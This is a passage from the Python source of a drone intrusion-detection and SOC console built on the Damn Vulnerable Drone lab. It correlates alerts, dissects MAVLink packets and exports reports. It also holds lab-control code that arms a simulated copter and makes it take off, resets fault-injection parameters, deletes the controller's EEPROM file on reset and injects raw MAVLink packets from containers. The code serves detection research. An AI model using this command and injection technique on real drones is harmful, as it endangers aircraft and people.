                    "risk_score": round(float(row.get("risk_score") or 0.0), 1),
                    "evidence_count": max(len(row.get("evidence_ids") or []), ev_by_source.get(f"ids:{prid}", 0)),
                    "mitre_ics": get_mitre_for_rule(prid),
                    "analyst": row.get("analyst"),
                    "notes": list(row.get("notes") or []),
                    "persisted": True,
                }
                if (
                    (not incident_id or p_inc["incident_id"] == incident_id)
                    and (not rule_id or p_inc["rule_id"] == rule_id)
                    and (not src_ip or src_ip in p_inc["source_ips"])
                    and (not session_id or p_inc["flight_session_id"] == session_id)
                ):
                    persisted_incs.append(p_inc)
        except Exception:
            pass

        if not focused_inc and incident_id:
            focused_inc = next((p for p in persisted_incs if p["incident_id"] == incident_id), None)
            if focused_inc:
                eff_rule_ids = [focused_inc["rule_id"]]
                eff_ips = list(focused_inc.get("source_ips") or [])
                if focused_inc.get("first_seen") and focused_inc.get("last_seen"):
                    win_min = win_min or max(0.0, float(focused_inc["first_seen"]) - 3.0)
                    win_max = win_max or (float(focused_inc["last_seen"]) + 3.0)

        if not facets["ip.src"] and persisted_incs:
            facets["ip.src"] = _top_counts([ip for p in persisted_incs for ip in p["source_ips"]])
        if not facets["rule.id"] and persisted_incs:
            facets["rule.id"] = _top_counts([p["rule_id"] for p in persisted_incs])
        if not facets["severity"] and persisted_incs:
            facets["severity"] = _top_counts([p["highest_severity"] for p in persisted_incs])
        if not facets["flight.session"] and persisted_incs:
            facets["flight.session"] = _top_counts([str(p["flight_session_id"] or "") for p in persisted_incs])

        # Build rich alert cards with embedded triggering telemetry snapshot
        alert_cards = []
        for a in matched_alerts[:limit]:
            forensic = self.alert_forensics.get(a.alert_id) or {}
            alert_cards.append({
                "alert_id": a.alert_id,
                "incident_id": f"INC-{a.drone_id}-{a.rule_id}",
                "timestamp": a.timestamp,
                "rule_id": a.rule_id,
                "category": a.category,
                "severity": a.severity,
                "confidence": a.confidence,
                "title": a.title,
                "description": a.description,
                "detection_latency_ms": a.detection_latency_ms,
                "indicators": list(a.indicators),
                "supporting_data": dict(a.supporting_data or {}),
                "reason_codes": list(forensic.get("reason_codes") or []),
                "supporting_features": dict(forensic.get("supporting_features") or {}),
                "detector_evidence": dict(forensic.get("detector_evidence") or {}),
                "evidence_id": forensic.get("evidence_id"),
                "flight_session_id": forensic.get("flight_session_id") or (a.supporting_data or {}).get("flight_session_id"),
                "trigger_event": forensic.get("event"),
                "triage": self._alert_triage_info(a),
            })

        # Select TShark packets windowed tightly around the pivot (skip subprocess for fast Queue loads)
        if include_packets:
            tlog_path = self.get_mavproxy_tap().tlog_path
            pkt_ips = [src_ip] if src_ip else eff_ips
            pkts, active_src = self.wireshark.select_packets(
                source=log_source,
                source_ips=pkt_ips,
                min_ts=win_min,
                max_ts=win_max,
                limit=limit,
                tlog_path=tlog_path,
            )
            tshark_res = self.wireshark.dissect(pkts, display_filter="", limit=limit)
            tshark_res["source"] = active_src
        else:
            tshark_res = {
                "tshark_available": True,
                "lua_dissector": "mavlink_2_common.lua",
                "source": log_source,
                "packet_count": 0,
                "packets": [],
                "sessions": [],
                "spi_facets": {},
            }

        # Read-only forensic evidence lookup
        chain_rule_ids = eff_rule_ids or sorted({a.rule_id for a in matched_alerts[:20]})
        evidence = self._query_evidence_for_chain(
            rule_ids=chain_rule_ids,
            incident_id=focused_inc["incident_id"] if focused_inc else incident_id,
            alert_id=alert_id,
            limit=40,
        )

        # If live alert memory was cleared by a restart, reconstruct read-only alert cards
        # directly from verified SHA-256 ALERT evidence rows in SQLite (zero fabricated data).
        if not alert_cards and evidence:
            try:
                with self.db.connect() as conn:
                    ev_ids = [e["evidence_id"] for e in evidence if e.get("artifact_type") == "ALERT"][:limit]
                    if ev_ids:
                        placeholders = ",".join("?" for _ in ev_ids)
                        rows = conn.execute(
                            f"SELECT evidence_id, payload_json, provenance_json, timestamp, flight_session_id "
                            f"FROM evidence_records WHERE evidence_id IN ({placeholders}) ORDER BY seq DESC",
                            ev_ids,
                        ).fetchall()
                        for row in rows:
                            payload = json.loads(row["payload_json"] or "{}")
                            prov = json.loads(row["provenance_json"] or "{}")
                            sd = dict(payload.get("supporting_data") or {})
                            if not sd.get("source_ip") and prov.get("src_ip"):
                                sd["source_ip"] = prov.get("src_ip")
                            if not sd.get("source_port") and prov.get("src_port") is not None:
                                sd["source_port"] = prov.get("src_port")
                            if not sd.get("source_host") and prov.get("src_host"):
                                sd["source_host"] = prov.get("src_host")
                            rid = str(payload.get("rule_id") or "")
                            if rule_id and rid != rule_id:
                                continue
                            if src_ip and str(sd.get("source_ip") or "") != src_ip:
                                continue
                            stored_trig = payload.get("trigger_event")
                            trig_ev = dict(stored_trig) if isinstance(stored_trig, dict) else {
                                "event_id": str(payload.get("alert_id") or row["evidence_id"]),
                                "timestamp": float(row["timestamp"] or 0.0),
                                "event_type": "PERSISTED_ALERT_EVIDENCE",
                                "message_type": str(sd.get("message_type") or "EVIDENCE"),
                                "source_ip": str(sd.get("source_ip") or ""),
                                "source_port": int(sd.get("source_port") or 0),
                                "source_host": str(sd.get("source_host") or "persisted-vault"),
                                "system_id": sd.get("system_id"),
                                "component_id": sd.get("component_id"),
                                "flight_mode": sd.get("flight_mode"),
                                "armed": sd.get("armed"),
                                "raw_payload": sd,
                            }
                            alert_cards.append({
                                "alert_id": str(payload.get("alert_id") or row["evidence_id"]),
                                "incident_id": f"INC-{prov.get('drone_id', 'UAV-01')}-{rid}",
                                "timestamp": float(row["timestamp"] or 0.0),
                                "rule_id": rid,
                                "category": str(payload.get("category") or ""),
                                "severity": str(payload.get("severity") or "MEDIUM"),
                                "confidence": float(payload.get("confidence") or 0.0),
                                "title": rid,
                                "description": str(payload.get("description") or ""),
                                "detection_latency_ms": float(payload.get("detection_latency_ms") or sd.get("detection_latency_ms") or 0.0),
                                "indicators": list(payload.get("reason_codes") or []),
                                "supporting_data": sd,
                                "reason_codes": list(payload.get("reason_codes") or []),
                                "supporting_features": dict(payload.get("supporting_features") or {}),
                                "detector_evidence": {},
                                "evidence_id": row["evidence_id"],
                                "flight_session_id": row["flight_session_id"] or payload.get("flight_session_id"),
                                "trigger_event": trig_ev,
                                "persisted": True,
                            })
            except Exception:
                pass

        # Correlation chain summary for focused view
        risk_exp = self.engine.fusion.get_explanation()
        inc_for_chain = focused_inc or (matched_incs[0] if len(matched_incs) == 1 else None)
        eff_alert_count = len(matched_alerts) or len(alert_cards)
        chain_steps = [
            {
                "stage": "Network & Packets",
                "tab": "tshark",
                "status": "ok" if tshark_res.get("packet_count", 0) > 0 or matched_logs else "pending",
                "count": int(tshark_res.get("packet_count", 0)),
                "detail": f"{tshark_res.get('packet_count', 0)} frames · {len(matched_logs)} log rows",
            },
            {
                "stage": "Triggered Alerts",
                "tab": "events",
                "status": "ok" if eff_alert_count > 0 else "pending",
                "count": eff_alert_count,
                "detail": (
                    f"{eff_alert_count} persisted alert(s) from vault"
                    if not matched_alerts and alert_cards
                    else f"{len(matched_alerts)} alert(s) across {len(facets['ip.src'])} source(s)"
                ),
            },
            {
                "stage": "Risk Assessment",
                "tab": "rule",
                "status": "ok",
                "count": 1,
                "detail": f"Score {(inc_for_chain or {}).get('risk_score', risk_exp.get('score', 0)):.1f}/100 ({(inc_for_chain or {}).get('highest_severity', risk_exp.get('level', 'LOW'))})",
            },
            {
                "stage": "Incident & Rule",
                "tab": "rule",
                "status": "ok" if inc_for_chain else "pending",
                "count": 1 if inc_for_chain else len(matched_incs),
                "detail": f"{inc_for_chain['incident_id']} [{inc_for_chain.get('lifecycle_status', inc_for_chain['status'])}]" if inc_for_chain else f"{len(matched_incs)} incident(s)",
            },
            {
                "stage": "Forensic Evidence",
                "tab": "evidence",
                "status": "ok" if evidence else "pending",
                "count": len(evidence),
                "detail": f"{len(evidence)} SHA-256 record(s)",
            },
        ]

        return {
            "pivot": {
                "incident_id": focused_inc["incident_id"] if focused_inc else incident_id,
                "alert_id": alert_id,
                "session_id": eff_session,
                "src_ip": src_ip,
                "rule_id": rule_id or (focused_inc["rule_id"] if focused_inc else None),
                "query": raw_q,
                "start_ts": win_min,
                "end_ts": win_max,
            },
            "timeline_buckets": buckets,
            "facets": facets,
            "incidents": matched_incs,
            "persisted_incidents": persisted_incs,
            "selected_incident": inc_for_chain,
            "selected_rule": self._rule_detail_for(inc_for_chain["rule_id"]) if inc_for_chain else (self._rule_detail_for(rule_id) if rule_id else None),
            "risk_explanation": risk_exp,
            "alerts": alert_cards,
            "telemetry": matched_logs[-limit:][::-1],
            "packet_logs": tshark_res,
            "evidence": evidence,
            "correlation_chain": chain_steps,
        }

    def get_investigation_campaigns(self, window_s: float = 60.0) -> dict:
        """Group correlated alerts/incidents into chronological flight-session or attacker kill-chains."""
        from src.security.mitre_ics import get_mitre_for_rule

        chain = self.get_investigation_chain(limit=150, include_packets=False)
        all_incs = list(chain.get("incidents") or []) + list(chain.get("persisted_incidents") or [])
        inc_by_rule = {i["rule_id"]: i for i in all_incs}

        # Pull recent ALERT rows (live alerts first, falling back to verified SQLite ALERT evidence)
        events: List[dict] = []
        if self.alerts:
            for a in self.alerts:
                sd = a.supporting_data or {}
                events.append({
                    "alert_id": a.alert_id,
                    "incident_id": f"INC-{a.drone_id}-{a.rule_id}",
                    "rule_id": a.rule_id,
                    "severity": a.severity,
                    "timestamp": float(a.timestamp),
                    "src_ip": str(sd.get("source_ip") or "unknown"),
                    "flight_session_id": sd.get("flight_session_id"),
                    "description": a.description,
                })
        else:
            try:
                with self.db.connect() as conn:
                    rows = conn.execute(
                        "SELECT evidence_id, payload_json, provenance_json, timestamp, flight_session_id "
                        "FROM evidence_records WHERE artifact_type='ALERT' ORDER BY seq DESC LIMIT 250"
                    ).fetchall()
                for row in rows:
                    p = json.loads(row["payload_json"] or "{}")
                    pr = json.loads(row["provenance_json"] or "{}")
                    sd = p.get("supporting_data") or {}
                    rid = str(p.get("rule_id") or "")
                    events.append({
                        "alert_id": str(p.get("alert_id") or row["evidence_id"]),
                        "incident_id": f"INC-{pr.get('drone_id', 'UAV-01')}-{rid}",
                        "rule_id": rid,
                        "severity": str(p.get("severity") or "MEDIUM"),
                        "timestamp": float(row["timestamp"] or 0.0),
                        "src_ip": str(sd.get("source_ip") or pr.get("src_ip") or "unknown"),
                        "flight_session_id": row["flight_session_id"] or p.get("flight_session_id"),
                        "description": str(p.get("description") or ""),
                    })
            except Exception:
                pass

        events.sort(key=lambda x: x["timestamp"])
        buckets: Dict[str, List[dict]] = {}
        for ev in events:
            if ev["flight_session_id"]:
                key = f"SESSION::{ev['flight_session_id']}"
            else:
                win_bucket = int(ev["timestamp"] // max(15.0, float(window_s)))
                key = f"IDLE::{ev['src_ip']}::{win_bucket}"
            buckets.setdefault(key, []).append(ev)

        campaigns: List[dict] = []
        for key, items in buckets.items():
            ordered_rules: List[str] = []
            tactics: List[str] = []
            seen_t: set[str] = set()
            source_ips: set[str] = set()
            inc_ids: List[str] = []
            seen_inc: set[str] = set()
            highest_sev = "LOW"
            for it in items:
                if not ordered_rules or ordered_rules[-1] != it["rule_id"]:
                    ordered_rules.append(it["rule_id"])
                source_ips.add(it["src_ip"])
                iid = it["incident_id"]
                if iid not in seen_inc:
                    seen_inc.add(iid)
                    inc_ids.append(iid)
                if SEVERITY_RANK.get(it["severity"], 0) > SEVERITY_RANK.get(highest_sev, 0):
                    highest_sev = it["severity"]
                mi = get_mitre_for_rule(it["rule_id"])
                t_label = f"{mi['technique_id']} ({mi['tactic']})" if mi.get("mapped") and mi.get("technique_id") else it["rule_id"]
                if t_label not in seen_t:
                    seen_t.add(t_label)
                    tactics.append(t_label)

            # Deduplicate long streaks (e.g. R004->R004) cleanly; keep distinct sequence order
            unique_seq = []
            for r in ordered_rules:
                if r not in unique_seq:
                    unique_seq.append(r)
            is_session = key.startswith("SESSION::")
            sid = key.split("::", 1)[1] if is_session else None
            max_risk = max((float(inc_by_rule.get(r, {}).get("risk_score") or 0.0) for r in unique_seq), default=0.0)
            campaigns.append({
                "campaign_id": f"CMP-{sid}" if sid else f"CMP-IDLE-{items[0]['src_ip']}-{int(items[0]['timestamp'])}",
                "scope": "FLIGHT_SESSION" if is_session else "IDLE_WINDOW",
                "flight_session_id": sid,
                "source_ips": sorted(source_ips),
                "rule_sequence": ordered_rules[:16],
                "unique_rules": unique_seq,
                "tactics": tactics,
                "incident_ids": inc_ids,
                "alert_count": len(items),
                "highest_severity": highest_sev,
                "peak_risk_score": round(max_risk, 1),
                "first_seen": items[0]["timestamp"],
                "last_seen": items[-1]["timestamp"],
                "duration_s": round(max(0.0, items[-1]["timestamp"] - items[0]["timestamp"]), 1),
                "is_multi_stage": len(unique_seq) >= 2,
                "latest_description": items[-1]["description"],
            })

        campaigns.sort(key=lambda c: (c["is_multi_stage"], c["last_seen"]), reverse=True)
        return {"campaigns": campaigns[:30], "total": len(campaigns)}

    def query_tshark_logs(
        self,
        display_filter: str = "",
        source_ip: Optional[str] = None,
        incident_id: Optional[str] = None,
        source: str = "live",
        limit: int = 80,
    ) -> dict:
        """Inspect live MAVLink capture or .tlog via tshark + mavlink_2_common.lua."""
        ips = [source_ip] if source_ip else []
        min_ts = None
        max_ts = None
        if incident_id:
            inc = next((i for i in self.get_soc_incidents()["incidents"] if i["incident_id"] == incident_id), None)
            if inc:
                if not ips:
                    ips = list(inc.get("source_ips") or [])
                min_ts = inc.get("first_seen")
                max_ts = inc.get("last_seen")
        tlog_path = self.get_mavproxy_tap().tlog_path
        pkts, active_src = self.wireshark.select_packets(
            source=source,
            source_ips=ips,
            min_ts=min_ts,
            max_ts=max_ts,
            limit=limit,
            tlog_path=tlog_path,
        )
        res = self.wireshark.dissect(pkts, display_filter=display_filter, limit=limit)
        res["source"] = active_src
        res["incident_id"] = incident_id
        return res

    def build_forensic_pcap(
        self,
        source_ip: Optional[str] = None,
        incident_id: Optional[str] = None,
        source: str = "live",
        limit: int = 300,
    ) -> bytes:
        """Export captured drone MAVLink frames as a Wireshark-ready PCAP."""
        ips = [source_ip] if source_ip else []
        min_ts = None
        max_ts = None
        if incident_id:
            inc = next((i for i in self.get_soc_incidents()["incidents"] if i["incident_id"] == incident_id), None)
            if inc:
                if not ips:
                    ips = list(inc.get("source_ips") or [])
                min_ts = inc.get("first_seen")
                max_ts = inc.get("last_seen")
        tlog_path = self.get_mavproxy_tap().tlog_path
        pkts, _ = self.wireshark.select_packets(
            source=source,
            source_ips=ips,
            min_ts=min_ts,
            max_ts=max_ts,
            limit=limit,
            tlog_path=tlog_path,
        )
        return self.wireshark.build_pcap(pkts)

    @staticmethod
    def get_lua_dissector_path():
        """Ensure and return path to ``mavlink_2_common.lua`` Wireshark dissector."""
        return ensure_lua_dissector()

    def get_source_ips(self) -> dict:
        """Return observed MAVLink packet source IPs, ports, host identities, and alert counts."""
        with self._lock:
            rows = []
            for rec in self.source_ip_stats.values():
                rows.append({
                    "ip": rec["ip"],
                    "host": rec["host"],
                    "ports": sorted(rec["ports"]),
                    "packet_count": rec["packet_count"],
                    "alert_count": rec["alert_count"],
                    "rules_triggered": sorted(rec["rules_triggered"]),
                    "first_seen": rec["first_seen"],
                    "last_seen": rec["last_seen"],
                    "last_sysid": rec["last_sysid"],
                    "is_attacker": rec["alert_count"] > 0,
                })
        rows.sort(key=lambda r: (r["alert_count"], r["packet_count"]), reverse=True)
        return {"sources": rows, "total": len(rows)}

    def get_soc_summary(
        self,
        drone_id: str = "UAV-01",
        incidents: Optional[List[dict]] = None,
        sources: Optional[List[dict]] = None,
    ) -> dict:
        """Return SOC-level posture, triage counts, event rate, and breakdowns."""
        inc_list = incidents if incidents is not None else self.get_soc_incidents()["incidents"]
        src_list = sources if sources is not None else self.get_source_ips()["sources"]
        status_counts = {s: 0 for s in VALID_TRIAGE_STATUSES}
        by_severity: Dict[str, int] = {}
        by_category: Dict[str, int] = {}
        by_rule: Dict[str, int] = {}
        latencies = []

        for inc in inc_list:
            status_counts[inc["status"]] = status_counts.get(inc["status"], 0) + 1
        for alert in self.alerts:
            by_severity[alert.severity] = by_severity.get(alert.severity, 0) + 1
            by_category[alert.category] = by_category.get(alert.category, 0) + 1
            by_rule[alert.rule_id] = by_rule.get(alert.rule_id, 0) + 1
            latencies.append(float(alert.detection_latency_ms or 0.0))

        now_wall = time.time()
        with self._lock:
            cutoff = now_wall - 10.0
            while self._recent_event_wall_times and self._recent_event_wall_times[0] < cutoff:
                self._recent_event_wall_times.popleft()
            eps = round(len(self._recent_event_wall_times) / 10.0, 2)

        risk = self.get_risk_score(drone_id)
        return {
            "drone_id": drone_id,
            "active_source": self.connection_string,
            "is_running": self.is_running,
            "total_events": self.message_count,
            "event_rate_eps": eps,
            "total_alerts": len(self.alerts),
            "total_incidents": len(inc_list),
            "incident_status": status_counts,
            "alerts_by_severity": by_severity,
            "alerts_by_category": by_category,
            "alerts_by_rule": by_rule,
            "source_ips": src_list,
            "avg_detection_latency_ms": round(sum(latencies) / len(latencies), 3) if latencies else 0.0,
            "risk_score": risk["score"],
            "risk_level": risk["level"],
        }

    def export_soc_report(self, fmt: str = "json") -> tuple[str, str]:
        """Export SOC incidents & alerts in JSON or CSV format. Returns (payload, media_type)."""
        incidents = self.get_soc_incidents()["incidents"]
        if (fmt or "json").lower() == "csv":
            buf = io.StringIO()
            fieldnames = [
                "incident_id", "drone_id", "rule_id", "rule_name", "tactic",
                "technique", "category", "highest_severity", "status", "count",
                "open_count", "avg_latency_ms", "first_seen", "last_seen",
                "latest_alert_id", "latest_description", "analyst", "playbook",
            ]
            writer = csv.DictWriter(buf, fieldnames=fieldnames, extrasaction="ignore")
            writer.writeheader()
            for inc in incidents:
                writer.writerow(inc)
            return buf.getvalue(), "text/csv"

        import json as _json
        payload = {
            "generated_at": time.time(),
            "summary": self.get_soc_summary(),
            "incidents": incidents,
            "alerts": self.get_alerts(limit=500),
        }
        return _json.dumps(payload, indent=2), "application/json"

    def get_dvd_status(self, max_age_s: float = 3.0) -> dict:
        """Probe wired Damn Vulnerable Drone host ports with a short TTL cache."""
        from src.config import config

        now = time.time()
        cached = self._dvd_status_cache
        if cached is not None and (now - cached[0]) < max_age_s and cached[1].get("active_ids_source") == self.connection_string:
            return cached[1]

        configured = config.dvd.get("ports") or [
            {"id": "simulator", "service": "DVD Simulator Console", "proto": "HTTP", "port": 8000, "target": "http://127.0.0.1:8000", "mavlink_conn": None, "role": "DVD Web Management"},
            {"id": "companion_web", "service": "DVD Companion Web UI", "proto": "HTTP", "port": 3000, "target": "http://127.0.0.1:3000", "mavlink_conn": None, "role": "Companion Web UI"},
            {"id": "companion_mavlink_tcp", "service": "DVD MAVLink Router (Companion)", "proto": "TCP", "port": 5760, "target": "127.0.0.1:5760", "mavlink_conn": "tcp:127.0.0.1:5760", "role": "MAVLink v2 TCP Server"},
            {"id": "fc_sitl_tcp", "service": "DVD Flight Controller SITL", "proto": "TCP", "port": 5762, "target": "127.0.0.1:5762", "mavlink_conn": "tcp:127.0.0.1:5762", "role": "FC SITL Serial0"},
            {"id": "ids_telemetry_udp", "service": "AeroShield SOC IDS Telemetry", "proto": "UDP", "port": 14550, "target": "0.0.0.0:14550", "mavlink_conn": "udp:0.0.0.0:14550", "role": "Primary IDS Feed"},
            {"id": "gcs_mavproxy_udp", "service": "DVD GCS MAVProxy", "proto": "UDP", "port": 14551, "target": "127.0.0.1:14551", "mavlink_conn": "udp:127.0.0.1:14551", "role": "GCS MAVProxy"},
            {"id": "qgc_udp", "service": "DVD QGroundControl Link", "proto": "UDP", "port": 14555, "target": "127.0.0.1:14555", "mavlink_conn": "udp:127.0.0.1:14555", "role": "QGroundControl v5.1.4"},
            {"id": "companion_mavlink_udp", "service": "DVD Companion MAVLink", "proto": "UDP", "port": 14540, "target": "127.0.0.1:14540", "mavlink_conn": "udp:127.0.0.1:14540", "role": "Companion Flask MAVLink"},
            {"id": "mavros_udp", "service": "DVD MAVROS Bridge", "proto": "UDP", "port": 14560, "target": "127.0.0.1:14560", "mavlink_conn": "udp:127.0.0.1:14560", "role": "ROS 2 MAVROS"},
            {"id": "rtsp_camera", "service": "DVD Onboard RTSP Camera", "proto": "TCP", "port": 554, "target": "rtsp://127.0.0.1:554", "mavlink_conn": None, "role": "RTSP Camera Stream"},
            {"id": "companion_ssh", "service": "DVD Companion SSH", "proto": "TCP", "port": 2223, "target": "ssh://127.0.0.1:2223", "mavlink_conn": None, "role": "Companion SSH"},
            {"id": "mavproxy_asterix_udp", "service": "DVD MAVProxy Asterix", "proto": "UDP", "port": 45454, "target": "127.0.0.1:45454", "mavlink_conn": None, "role": "MAVProxy Asterix"},
        ]

        dvd_ports = []
        for item in configured:
            entry = dict(item)
            proto = entry.get("proto", "TCP")
            port = int(entry["port"])
            if proto in ("TCP", "HTTP"):
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.08)
                try:
                    entry["reachable"] = (sock.connect_ex(("127.0.0.1", port)) == 0)
                except OSError:
                    entry["reachable"] = False
                finally:
                    sock.close()
            else:
                entry["reachable"] = True
            dvd_ports.append(entry)

        result = {
            "ports": dvd_ports,
            "stages": self._fetch_dvd_stages(config.dvd.get("simulator_url", "http://127.0.0.1:8000")),
            "simulator_url": config.dvd.get("simulator_url", "http://127.0.0.1:8000"),
            "companion_url": config.dvd.get("companion_url", "http://127.0.0.1:3000"),
            "active_ids_source": self.connection_string,
            "dvd_network": self.dvd_client.discover_network(),
        }
        self._dvd_status_cache = (now, result)
        return result

    @staticmethod
    def _fetch_dvd_stages(sim_url: str) -> List[dict]:
        """Read authoritative stage statuses from DVD Simulator HTML (window.__STAGES__)."""
        import json as _json
        import re as _re
        import httpx

        url = f"{(sim_url or 'http://127.0.0.1:8000').rstrip('/')}/"
        try:
            resp = httpx.get(url, timeout=1.5)
            if resp.status_code != 200:
                return []
            m = _re.search(r"window\.__STAGES__\s*=\s*(\[[\s\S]*?\]);", resp.text)
            if not m:
                return []
            raw = _json.loads(m.group(1))
            if not isinstance(raw, list):
                return []
            return [
                {"code": str(s.get("code", "")).lower(), "status": str(s.get("status", "Disabled")).lower()}
                for s in raw
                if isinstance(s, dict) and s.get("code")
            ]
        except Exception:
            return []

    def _open_fc_link(self, target_tcp: str, source_system: int = 255):
        """Connect to DVD ArduCopter SITL (1:1), skipping companion/GCS heartbeats."""
        from pymavlink import mavutil

        master = mavutil.mavlink_connection(target_tcp, source_system=source_system)
        deadline = time.time() + 2.5
        found_fc = False
        while time.time() < deadline:
            hb = master.recv_match(type="HEARTBEAT", blocking=True, timeout=0.4)
            if hb is not None and hb.get_srcSystem() == 1 and hb.get_srcComponent() == 1:
                found_fc = True
                break
        master.target_system = 1
        master.target_component = 1
        if not found_fc:
            return master, False
        return master, True

    def _ensure_guided_flight(self, master) -> None:
        """Ensure DVD quadcopter is in GUIDED mode and airborne so Gazebo :8000 shows physical effects."""
        from pymavlink import mavutil

        master.mav.set_mode_send(1, mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED, mavutil.mavlink.COPTER_MODE_GUIDED)
        time.sleep(0.1)
        master.mav.command_long_send(
            1, 1, mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM, 0,
            1, 21196, 0, 0, 0, 0, 0,
        )
        time.sleep(0.2)
        if not self.telemetry.get("armed") or (self.telemetry.get("relative_alt") or 0) < 2.0:
            master.mav.command_long_send(
                1, 1, mavutil.mavlink.MAV_CMD_NAV_TAKEOFF, 0,
                0, 0, 0, 0, 0, 0, 15.0,
            )
            time.sleep(0.35)

    def _restore_sitl_faults(self, target_tcp: str = "tcp:127.0.0.1:5760",
                             clear_mission: bool = True) -> None:
        """Reset any injected SITL simulation fault parameters back to healthy defaults."""
        from pymavlink import mavutil

        if clear_mission:
            l3 = self.engine.level3
            l3.in_deviation_episode = False
            l3.episode_consistent_since = 0.0
            l3.planned_waypoints.clear()
            l3._mission_by_seq.clear()

        try:
            master, ok = self._open_fc_link(target_tcp)
            if ok:
                defaults = [
                    (b"SIM_GPS_DISABLE", 0.0),
                    (b"SIM_GPS_NUMSATS", 10.0),
                    (b"SIM_BATT_VOLTAGE", 12.6),
                    (b"SIM_GPS_GLITCH_X", 0.0),
                    (b"SIM_GPS_GLITCH_Y", 0.0),
                    (b"FENCE_ENABLE", 0.0),
                    (b"RTL_ALT", 1500.0),
                ]
                for pname, val in defaults:
                    master.mav.param_set_send(1, 1, pname, val, mavutil.mavlink.MAV_PARAM_TYPE_REAL32)
                if clear_mission:
                    master.waypoint_clear_all_send()
            master.close()
        except Exception:
            pass

    def reset_vehicle_baselines(self) -> None:
        """Clear ephemeral detector clock, GPS lock, and phase baselines on SITL reset/boot."""
        with self._lock:
            self.engine.reset_vehicle_baselines()

    def trigger_dvd_action(self, action: str) -> dict:
        """Proxy a lifecycle/stage, fault reset, or QGC launch action to DVD Simulator Console."""
        import httpx
        from src.config import config

        allowed = {"stage1", "stage2", "stage3", "stage4", "reset", "qgc", "reset-faults"}
        act = (action or "").strip().lower()
        if act not in allowed:
            return {"status": "invalid_action", "valid": sorted(allowed)}

        if act == "reset-faults":
            self._restore_sitl_faults()
            return {"status": "ok", "action": act, "message": "SITL fault parameters restored to healthy defaults"}

        if act == "reset":
            self._restore_sitl_faults()
        elif act == "stage1":
            # Clear prior boot clock/GPS lock before SITL boots to prevent cross-boot R010/R011 races.
            self.reset_vehicle_baselines()

        sim_url = config.dvd.get("simulator_url", "http://127.0.0.1:8000").rstrip("/")
        try:
            resp = httpx.post(f"{sim_url}/{act}", timeout=45.0)
            self._dvd_status_cache = None
            if act == "reset" and resp.status_code < 400:
                import subprocess as _sp
                try:
                    _sp.run(
                        ["docker", "exec", "flight-controller", "rm", "-f", "/ardupilot/eeprom.bin"],
                        capture_output=True,
                        timeout=5,
                        check=False,
                    )
                except Exception:
                    pass
                self.reset_vehicle_baselines()
                fl = getattr(self, "flight_lifecycle", None)
                if fl is not None:
                    fl.reset_from_simulator("DVD simulator reset by operator.")
            if act == "stage1" and resp.status_code < 400:
                from src.api.dvd_proxy import _reset_stale_stages_after_stage1
                _reset_stale_stages_after_stage1()
                self.wire_dvd_telemetry()
                if self.mavproxy_tap is not None:
                    try:
                        self.mavproxy_tap.start(launch_container_mavproxy=False)
                    except Exception:
                        pass
            if act == "stage2" and resp.status_code < 400:
                from src.api.dvd_proxy import _probe_fc_armed_tcp, _revert_dvd_stage2
                armed_ok = bool((self.telemetry or {}).get("armed")) or self.flight_lifecycle.is_session_active()
                if not armed_ok:
                    armed_ok = _probe_fc_armed_tcp(timeout_s=2.5)
                if not armed_ok:
                    _revert_dvd_stage2()
                    self._dvd_status_cache = None
                    return {
                        "status": "error",
                        "action": act,
                        "http_status": 409,
                        "detail": "Stage 2 did not arm the drone (check battery / PreArm). Restore Drone State or Reset Simulator, then retry Stage 1 -> Stage 2.",
                    }
            return {
                "status": "ok" if resp.status_code < 400 else "error",
                "action": act,
                "http_status": resp.status_code,
                "message": resp.text[:300] if act == "qgc" else f"DVD {act} triggered (HTTP {resp.status_code})",
            }
        except Exception as exc:
            return {"status": "error", "action": act, "detail": str(exc)}

    def wire_dvd_telemetry(self) -> dict:
        """Ensure DVD Companion Computer pushes telemetry to AeroShield (:14550/:14552) and QGC (:14555)."""
        import httpx
        from src.config import config

        comp_url = config.dvd.get("companion_url", "http://127.0.0.1:3000").rstrip("/")
        desired = [
            {"ip": "10.13.0.1", "port": 14550},
            {"ip": "10.13.0.1", "port": 14552},
            {"ip": "10.13.0.4", "port": 14555},
        ]
        try:
            existing = httpx.get(f"{comp_url}/telemetry/udp-destinations", timeout=5.0).json()
            # Remove NAT-rewritten 172.17.0.1:14550 if present so genuine 10.13.0.3 IP is observed
            for dest in existing:
                if dest.get("ip") == "172.17.0.1" and int(dest.get("port", 0)) == 14550:
                    try:
                        httpx.post(f"{comp_url}/telemetry/remove-udp-destination", json=dest, timeout=5.0)
                    except Exception:
                        pass
            existing_set = {(d.get("ip"), int(d.get("port", 0))) for d in existing}
            added = []
            for dest in desired:
                if (dest["ip"], dest["port"]) not in existing_set:
                    httpx.post(f"{comp_url}/telemetry/add-udp-destination", json=dest, timeout=5.0)
                    added.append(dest)
            return {"status": "wired", "added": added, "destinations": desired}
        except Exception as exc:
            return {"status": "error", "detail": str(exc)}

    def get_dvd_attacks(self) -> dict:
        """Return catalog of all 14 DVD attack scenarios with live detection status and official DVD walkthrough refs."""
        alerts_by_rule: Dict[str, List[SecurityAlert]] = {}
        for alert in self.alerts:
            alerts_by_rule.setdefault(alert.rule_id, []).append(alert)

        sol_meta = get_dvd_solution_metadata()
        attacks = []
        for item in DVD_ATTACK_CATALOG:
            entry = dict(item)
            if item["id"] in sol_meta:
                entry.update(sol_meta[item["id"]])
            matched = alerts_by_rule.get(item["rule_id"], [])
            latest = matched[-1] if matched else None
            entry["detected"] = len(matched) > 0
            entry["alert_count"] = len(matched)
            entry["detected_source_ips"] = sorted({
                (a.supporting_data or {}).get("source_ip", "127.0.0.1") for a in matched
            })
            entry["latest_source_ip"] = (latest.supporting_data or {}).get("source_ip") if latest else None
            entry["latest_source_host"] = (latest.supporting_data or {}).get("source_host") if latest else None
            entry["latest_alert_time"] = latest.timestamp if latest else None
            attacks.append(entry)
        return {"attacks": attacks, "total": len(attacks)}

    def _send_mavlink_from_container(self, container: str, packets: List[bytes],
                                     target_ip: str = "10.13.0.1", target_port: int = 14550,
                                     delay_s: float = 0.05) -> dict:
        """Transmit raw MAVLink packets from inside a DVD Docker container so genuine container IPs arrive."""
        import json as _json
        import subprocess

        hex_list = [pkt.hex() for pkt in packets]
        py_snippet = (
            "import json,socket,sys,time;"
            "data=json.loads(sys.stdin.read());"
            "s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);"
            "dst=(data['ip'],int(data['port']));"
